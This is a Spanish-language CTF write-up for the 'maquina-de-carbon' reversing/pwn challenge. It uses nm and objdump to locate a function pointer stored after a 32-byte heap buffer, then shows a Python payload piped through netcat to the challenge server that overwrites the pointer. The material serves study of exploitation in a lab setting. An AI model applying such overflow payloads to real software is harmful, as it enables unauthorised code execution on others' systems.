---
title: "maquina-de-carbon"
tags: [ctf, reversing, pwn, buffer-overflow, linux, x86-64, netcat]
reto: "Tropical Adviento 21 - maquina-de-carbon"
pieza: "pendiente (probablemente 21/24)"
---

# Reto 21 — `maquina-de-carbon` (buffer overflow y puntero a función)

| Dato | Valor |
|---|---|
| Categoría | Reverse Engineering / Binary Exploitation |
| Técnica | Buffer overflow controlado → sobrescritura de puntero a función |
| Arquitectura | Linux x86-64 (ELF 64-bit, estático, no stripped) |
| Objetivo remoto | `chals.tropicalhunters.com:9018` |
| Flag | Pendiente de confirmar contra el servidor |
| Pieza | No obtenida en la copia local |

## 1. Identificar el ejecutable

```bash
file maquina-de-carbon
```

- ELF 64-bit, x86-64.
- Estático.
- **No stripped** → conserva los nombres de funciones.

## 2. Buscar funciones interesantes

```bash
nm -n maquina-de-carbon
```

```text
0000000001013860 T apagar_maquina
0000000001013930 T main
00000000010139e0 t modo_carbon
```

`apagar_maquina` es el objetivo: apaga la máquina e intenta leer la flag.

## 3. Analizar `main`

```bash
objdump -d -Mintel maquina-de-carbon
```

Dentro de `main`:

```asm
mov edi, 0x28
call malloc              ; reserva 40 bytes (0x28)
...
mov QWORD PTR [rax+0x20], rcx   ; guarda puntero a función en el offset 0x20 (byte 32)
...
mov esi, 0x28
call leer_exacto         ; lee exactamente 40 bytes del usuario
...
call QWORD PTR [rax+0x20]       ; ejecuta el puntero guardado
```

## 4. Identificar la vulnerabilidad

Distribución del bloque de 40 bytes:

| Posición | Contenido |
|---|---|
| 0–31 | Búfer de datos |
| 32–39 | Puntero a función |

Se leen 40 bytes sin validar y los últimos 8 sobrescriben el puntero a función → se puede redirigir la ejecución a `apagar_maquina` (`0x1013860`).

## 5. Construir el payload

```python
import struct

payload = b"A" * 32
payload += struct.pack("<Q", 0x1013860)
```

- `b"A" * 32` llena el búfer hasta el puntero.
- `struct.pack("<Q", ...)` empaqueta la dirección en 8 bytes little-endian.

## 6. Enviarlo al servidor remoto

```bash
python3 -c 'import sys,struct; sys.stdout.buffer.write(b"A"*32 + struct.pack("<Q",0x1013860))' \
  | nc chals.tropicalhunters.com 9018
```

> [!warning]
> El programa lee **exactamente 40 bytes**. No agregues `\n` ni espacios al payload o se desalinea.

## Chuleta de comandos

```bash
file maquina-de-carbon                  # tipo, arquitectura, stripped o no
nm -n maquina-de-carbon                 # símbolos ordenados por dirección
objdump -d -Mintel maquina-de-carbon    # desensamblar con sintaxis Intel
objdump -d -Mintel maquina-de-carbon | grep -A40 "<main>:"
objdump -d -Mintel maquina-de-carbon | grep -A40 "<apagar_maquina>:"

# Payload (32 relleno + dirección little-endian)
python3 -c 'import sys,struct; sys.stdout.buffer.write(b"A"*32 + struct.pack("<Q",0x1013860))' \
  | nc chals.tropicalhunters.com 9018
```

## Resultado

`apagar_maquina` intenta abrir:

```text
/app/flag.txt
flag.txt
```

En la copia local no había `flag.txt`, así que la flag no se mostró. **Pendiente** lanzar el payload al servidor `chals.tropicalhunters.com:9018` para obtener la flag y la pieza.

## Lección

> [!success]
> Un puntero a función dentro de una estructura en heap es un objetivo de sobrescritura tan válido como un return address. Si el binario no está stripped, `nm` te da la dirección de la función oculta directa. Y cuenta los bytes exactos que lee el programa (`leer_exacto`) para no romper el payload con un salto de línea.
